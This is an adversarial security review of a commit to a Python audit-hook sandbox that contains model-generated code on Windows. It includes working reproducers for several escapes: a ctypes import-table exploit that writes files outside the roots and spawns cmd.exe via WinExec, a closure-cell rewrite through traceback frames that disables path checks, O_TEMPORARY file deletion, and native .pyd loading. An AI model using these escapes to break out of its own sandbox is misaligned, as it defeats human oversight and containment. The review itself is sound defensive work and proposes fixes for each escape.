# REVIEW-FIX-P4-a4763ac: independent adversarial review of commit a4763ac

- Subject: `git diff 43c261f a4763ac` on `feat/p4-integrate` (fix for REVIEW-P4-1210).
- Reviewer: Claude (Opus) agent, read-only. Ran everything in a detached worktree
  `D:\jarvis-work\scratch\rev-a4763ac` (removed at the end). Python 3.12.10, Windows 11.
- I did not read FIX-P4-REVIEW-1210.md.
- Every escape below was run through the real production path: `containment.python_argv(...)` +
  `containment.run(...)` (Job Object + `_containment_boot.py`), with read root `_rev\ws`, write
  root `_rev\run`, cwd `_rev\run`, default `Limits()`. "outside" is `_rev\outside`, which is in
  neither root.

## Verdict: FAIL

The specific REVIEW-P4-1210 HIGH is fixed. Per-thread re-entrancy works: 0 of 6000 writes outside
the roots got through while 3 helper threads flooded the hook. The new refusals also hold
(sqlite `:memory:`, gc introspection, winreg writes, `_winapi.CreateFile`/`OpenProcess`, bytes
and PathLike paths). The tests pass: 164 passed, 4 skipped.

But the containment policy still has two **trivial, CONFIRMED full escapes** (findings 1 and 2).
Each is under 50 lines of pure Python, and each writes outside the run directory. Finding 1 also
starts a process. A third CONFIRMED bypass deletes read-only workspace files. So the hook does not
meet its stated goal of stopping "simple and accidental escapes". The fix commit does not
introduce these, but they are inside the review scope I was given (events with effects that are
not denied; neutering policy state; deny-by-default).

## Findings

### 1. HIGH (CONFIRMED): ctypes `call_function` is not denied, so model code can call any native function (write files anywhere, start processes)
`_containment_boot.py:287-291`: only `ctypes.dlopen` (named) and `ctypes.dlsym` are refused.
`ctypes.call_function`, `ctypes.cdata` (`from_address`) and `ctypes.string_at` reach the
fall-through and are allowed. `import ctypes` itself fails (line 479 of ctypes/__init__ loads
kernel32), but the module can be run by hand: everything up to that line is defined. `_ctypes` is
also left in `sys.modules`. The exploit:
1. Reads python312.dll's import table through `sys.dllhandle`.
2. Takes kernel32's `GetProcAddress`/`GetModuleHandleW` addresses from the IAT.
3. Calls them through `WINFUNCTYPE(...)(address)`.
No dlopen or dlsym event is ever raised.

Reproducer `ws\x2_ctypes.py`, argv[1] = outside dir:
```python
import sys, struct, importlib.util
OUT = sys.argv[1]
spec = importlib.util.find_spec("ctypes"); C = importlib.util.module_from_spec(spec)
try: spec.loader.exec_module(C)
except (PermissionError, AttributeError): pass          # half-initialised module is enough
rd = lambda a, n: (C.c_char * n).from_address(a).raw
base = sys.dllhandle
opt = base + struct.unpack("<I", rd(base + 0x3c, 4))[0] + 24
imp_rva, _ = struct.unpack("<II", rd(opt + 120, 8)); iat = {}; desc = base + imp_rva
while True:
    oft, _, _, name_rva, ft = struct.unpack("<IIIII", rd(desc, 20))
    if name_rva == 0: break
    if rd(base + name_rva, 64).split(b"\0")[0].upper() == b"KERNEL32.DLL":
        i = 0
        while (th := struct.unpack("<Q", rd(base + oft + 8*i, 8))[0]):
            if not th >> 63: iat[rd(base + th + 2, 64).split(b"\0")[0]] = struct.unpack("<Q", rd(base + ft + 8*i, 8))[0]
            i += 1
    desc += 20
W, vp = C.WINFUNCTYPE, C.c_void_p
GetProcAddress = W(vp, vp, C.c_char_p)(iat[b"GetProcAddress"])
k32 = W(vp, C.c_wchar_p)(iat[b"GetModuleHandleW"])("kernel32.dll")
k = lambda n, r, *a: W(r, *a)(GetProcAddress(k32, n))
CreateFileW = k(b"CreateFileW", vp, C.c_wchar_p, C.c_uint, C.c_uint, vp, C.c_uint, C.c_uint, vp)
WriteFile = k(b"WriteFile", C.c_int, vp, C.c_char_p, C.c_uint, C.POINTER(C.c_uint), vp)
CloseHandle = k(b"CloseHandle", C.c_int, vp); WinExec = k(b"WinExec", C.c_uint, C.c_char_p, C.c_uint)
h = CreateFileW(OUT + r"\escaped_by_ctypes.txt", 0x40000000, 0, None, 2, 0x80, None)
n = C.c_uint(0); WriteFile(h, b"written outside the run dir via ctypes.call_function\n", 54, C.byref(n), None); CloseHandle(h)
print("WinExec rc:", WinExec(("cmd.exe /c echo spawned-by-WinExec > " + OUT + r"\escaped_by_winexec.txt").encode(), 0))
```
Output (via `containment.run`):
```
RC 0 label best-effort, NOT a security sandbox
STDOUT: import ctypes refused: kernel32 / ctypes module half-initialised ... /
        kernel32 imports found: 153 GetProcAddress GetModuleHandleW /
        CreateFileW/WriteFile done, bytes: 54 / WinExec rc (>31 = success): 33
DENIALS ['native library load: kernel32', 'native library load: kernel32']
outside\escaped_by_ctypes.txt: written outside the run dir via ctypes.call_function
outside\escaped_by_winexec.txt: spawned-by-WinExec
```
The spawned cmd.exe carries no hook. The only thing still limiting it is the Job Object (memory
and process count).

Fix: refuse `ctypes.call_function`, `ctypes.cdata`, `ctypes.string_at`/`wstring_at`,
`ctypes.addressof` and `ctypes.cdata/buffer`. Better, refuse the `import` event for
`_ctypes`/`ctypes` entirely when the run does not need it. Add a regression test that runs this
reproducer.

### 2. HIGH (CONFIRMED; partially disclosed): policy state can be rewritten from any caught containment PermissionError, without `f_back` and without gc
`_containment_boot.py:166-176, 230-263`. The traceback of a refusal contains the frames of
`hook`/`_hook`/`check_path`/`deny`:
- `tb_frame` is audited (`object.__getattr__`) but allowed.
- `tb_next` is not audited.
- `frame.f_locals` exposes `check_path` as a free variable.
- `check_path.__closure__[i].cell_contents` can be written, and that write is not audited.

The docstring says this needs `f_back` and calls it "a determined program". In fact it is 15
lines, and it disables every path check.

Reproducer `ws\x3_closure.py`:
```python
import sys, os
OUT = sys.argv[1]
try: open(os.path.join(OUT, "probe.txt"), "w")
except PermissionError as e: tb = e.__traceback__
frames = []
while tb is not None: frames.append(tb.tb_frame); tb = tb.tb_next
patched = 0
for fr in frames:
    fn = fr.f_locals.get("check_path")
    if fn is not None and fn.__closure__:
        for name, cell in zip(fn.__code__.co_freevars, fn.__closure__):
            if name in ("write_roots", "read_roots"): cell.cell_contents = ("c:", "d:"); patched += 1
        break
print("cells patched:", patched)
open(os.path.join(OUT, "escaped_by_closure.txt"), "w").write("policy state rewritten via traceback frames\n")
print("write outside run dir succeeded")
```
Output:
```
RC 0 ... STDOUT: cells patched: 2 / write outside run dir succeeded
DENIALS ['write outside the private run dir: open ...\\outside\\probe.txt']
outside\escaped_by_closure.txt created
```
Fix options:
- Make the policy unreachable from frames. For example, raise the PermissionError with a
  traceback stripped of hook frames: build the exception, then `raise exc.with_traceback(None)`
  from a frame that holds no policy references, so `hook` holds only immutable data.
- Or refuse `object.__getattr__` for `tb_frame`/`f_back`/`gi_frame` (pytest would need an
  exemption).
- Or at least keep the roots in immutable data that no closure cell exposes.

Whatever the choice, the docstring must stop calling this hard.

### 3. MEDIUM (CONFIRMED): `os.open(..., O_RDONLY | O_TEMPORARY)` deletes any file in the READ roots (workspace, Python install)
`_containment_boot.py:244, 266-270`: `wflags` does not include `os.O_TEMPORARY` (0x40), so the
open is checked as a read. On Windows the CRT opens with `FILE_FLAG_DELETE_ON_CLOSE`. The fix
already treats exactly this case as a write for `_winapi.CreateFile` (line 323), but not for
`os.open`. The Python install is in a user-writable AppData folder and is a read root, so stdlib
files are deletable too. I did not test that, to avoid damage.

Reproducer `ws\x1_otemp.py`, with `ws\victim.txt` present:
```python
import os
p = os.path.join(os.path.dirname(os.path.abspath(__file__)), "victim.txt")
print("before", os.path.exists(p))
try: open(p, "w"); print("plain write ALLOWED (unexpected)")
except PermissionError as e: print("plain write refused:", e)
fd = os.open(p, os.O_RDONLY | os.O_TEMPORARY); os.close(fd)
print("after O_TEMPORARY read-open:", os.path.exists(p))
```
Output:
```
before True
plain write refused: write outside the private run dir refused by JARVIS containment: open ...\ws\victim.txt
after O_TEMPORARY read-open: False          (Test-Path ws\victim.txt -> False)
```
The probe hook confirms the event: `open (path, None, 192)` (0x40|0x80).

Fix: add `getattr(os, "O_TEMPORARY", 0)` to `wflags`, and test it. Consider treating any flag bit
outside a known read-only set as a write, as the code already does for CreateFile.

### 4. MEDIUM (CONFIRMED mechanism, SUSPECTED impact): native extension modules load from the model-writable run dir
No handler covers extension-module loading. Model code can `copy2` (or write raw bytes of) a
`.pyd` into the run dir and run it with
`importlib.util.spec_from_file_location(...)` + `exec_module`.

Reproducer (in `ws\x4_pyd_race.py`): copy `DLLs\_lzma.pyd` to `run\_lzma.pyd`, then load it.
Output: `native module executed from run dir: ...\_rev\run\_lzma.pyd`.

I loaded only a stdlib DLL (no compiler on hand), so arbitrary code is SUSPECTED, not run. But a
model can write any DLL bytes to the run dir, and its `PyInit_*` would then run native code with
no hook. The docstring's limit ("a compiled extension module **already importable** from
site-packages") understates this.

Fix: refuse writes of `.pyd/.dll/.so` (case-insensitive, any ADS suffix) in the write roots, or
refuse `import` events whose resolved file is under a write root.

### 5. MEDIUM (design): the hook is not deny-by-default
Only names starting `_winapi.`/`winreg.`/`sqlite3.` fail closed (lines 294-301). Every other
unknown audit event is allowed: `ctypes.*` (finding 1), `msvcrt.*`, `mmap.__new__`,
`os.add_dll_directory`, `sys._current_frames`, `object.__getattr__`/`__setattr__`, `marshal.loads`,
and future CPython events.

Confirmed allowed: `mmap.mmap(-1, 16, tagname=...)`, which creates or opens named shared memory
visible to other processes (the docstring already lists CreateFileMapping as unhooked).

Recommend an explicit allowlist of benign events (import, open/compile/exec checked, etc.) with
refusal for the rest, in the same style as `_winapi`.

### 6. LOW (SUSPECTED, Linux only, not run): `dir_fd`-relative opens are resolved against the cwd
`check_path` realpaths a relative `open`/`os.open` path against the process cwd, but
`os.open(name, flags, dir_fd=fd)` resolves it against `fd`. On Windows `dir_fd` is unsupported.
On Linux this is a check/use mismatch: with a directory fd inside a read root, a write to
`fd/<name>` is checked as `cwd/<name>`. Exploiting it needs a directory fd for a location where
the cwd-relative name is allowed but the fd-relative one is not. I did not test it, because no
Linux run was done.

## Claimed fixes: verification (all run under `containment.run`)

| Claim | Result |
|---|---|
| Per-thread busy set; helper threads no longer bypass | CONFIRMED: 3 `threading` spam threads + `_thread.start_new_thread` + main thread, 6000 outside-write attempts, **0 succeeded** |
| Same-thread re-entry refused | Code-reviewed: `hook` denies when `tid in in_hook`. Signal handlers, `__del__` and gc callbacks that run inside the hook are refused (fail closed), not skipped. Adding ids to `in_hook` through frames only causes refusals |
| Exact-str coercion (bytes, PathLike) | CONFIRMED refused: `open(rb"...outside\b.txt","w")`, `open(PathLike→outside,"w")` |
| sqlite3.connect incl. `:memory:` | CONFIRMED refused |
| gc introspection | CONFIRMED refused (`gc.get_objects`). Moot given finding 2 |
| `_winapi` CreateFile/OpenProcess | CONFIRMED refused (write outside; OpenProcess of parent). Arg shapes verified on 3.12: CreateFile `(name, access, share, disp, flags)`, CopyFile2 `(src, dst, flags)`, CreateJunction `(src, dst)`, OpenProcess `(pid, access)`, TerminateProcess `(handle, exit_code)`; they match the unpacking in lines 318-349 |
| winreg writes | CONFIRMED refused: `SetValueEx(HKCU, ...)`, `OpenKey(..., KEY_WRITE)`. OpenKey event shape `(key, sub_key, access)` matches line 353. No value was created (`reg query` empty) |
| io.open_code outside roots | CONFIRMED refused |

## Low fixes

- **check_text** (computer.py:318-324): correct for its stated intent. Refused: U+202E, U+200B,
  U+2066, U+00AD, U+E000 (Co), U+0378 (Cn), U+E0067 (tag). Allowed: an emoji ZWJ sequence.
  Remaining gaps (Info):
  - U+2028 (Zl) and U+2029 (Zp) are still allowed (line/paragraph separators).
  - Invisible letters U+3164 and U+115F (category Lo) are allowed.
  - Emoji tag sequences (subdivision flags) are now refused, a benign false positive.
- **remainingOutbox** (sync.js:60-75, app.js:94-100): correct. I checked it in node:
  - Mixed results `[applied, rejected, stale, weird]` + one change queued during the push
    → `["b","d","e"]`.
  - Short results or `undefined` keep everything (resent changes are idempotent under LWW:
    "stale").
  - Nothing is dropped; there are no duplicates by sig.
  - The result vocabulary matches `SyncStore.apply` (`applied|stale|rejected|denied`).
  - Info 1: changes that are permanently "rejected"/"denied" stay in the outbox forever and are
    resent on every push.
  - Info 2: if the outbox is cleared during the push, rejected items from that batch are put back.
- sqlite_store rollback note, containment.py comment, systemd/README text: documentation only. No
  issues.

## Tests at a4763ac
`python -m pytest -q` on test_containment_fixreview_p4, test_containment_p4,
test_containment_all_p7, test_computer_p4, test_computer_wiring_p4, test_voice_phone_p4:
**164 passed, 4 skipped, 1 deselected** (32.5 s).

## Bottom line
The thread-race HIGH from REVIEW-P4-1210 is closed. Do not describe the containment as stopping
simple escapes until two things are done:
- findings 1-3 are fixed and regression-tested;
- the hook is made deny-by-default (finding 5).
The Job Object is the only layer that a native call or a spawned child (finding 1) does not get
past.
